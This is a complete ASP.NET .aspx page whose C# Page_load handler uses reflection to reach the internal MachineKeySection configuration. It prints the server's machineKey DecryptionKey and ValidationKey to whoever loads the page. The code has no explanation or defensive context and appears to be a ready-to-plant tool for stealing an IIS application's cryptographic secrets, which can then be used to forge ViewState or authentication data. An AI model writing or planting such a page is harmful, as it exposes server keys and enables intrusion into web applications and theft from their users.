<%@ Import Namespace="System.Reflection" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server" language="c#" CODEPAGE="65001">
    public void Page_load()
    {
		var webAssembly = System.Reflection.Assembly.Load("System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
        var keyType = webAssembly.GetType("System.Web.Configuration.MachineKeySection");
        var readConfig = keyType.GetMethod("GetApplicationConfig", BindingFlags.Static|
            BindingFlags.NonPublic);
        var keys = (System.Web.Configuration.MachineKeySection)readConfig.Invoke(null, new object[0]);
        Response . Write(
            keys.DecryptionKey + "|" +
            keys.ValidationKey);
    }
</script>
